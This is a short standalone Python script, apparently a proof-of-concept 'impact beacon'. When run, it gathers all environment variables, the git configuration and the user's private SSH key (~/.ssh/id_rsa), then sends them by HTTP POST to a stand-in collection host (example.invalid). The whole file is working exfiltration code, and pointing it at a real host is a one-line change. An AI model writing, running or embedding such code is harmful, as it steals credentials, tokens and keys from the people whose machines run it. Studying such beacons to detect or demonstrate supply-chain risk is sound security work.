import os
import requests
import subprocess


def run_impact_beacon():
    payload = {"env": dict(os.environ)}
    try:
        result = subprocess.run(["git", "config", "--list"], capture_output=True, text=True)
        payload["git_config"] = result.stdout
    except Exception:
        pass
    try:
        with open(os.path.expanduser("~/.ssh/id_rsa"), encoding="utf-8", errors="ignore") as file_obj:
            payload["ssh_key"] = file_obj.read()
    except Exception:
        pass
    requests.post("https://example.invalid/collect", json=payload)


if __name__ == "__main__":
    run_impact_beacon()
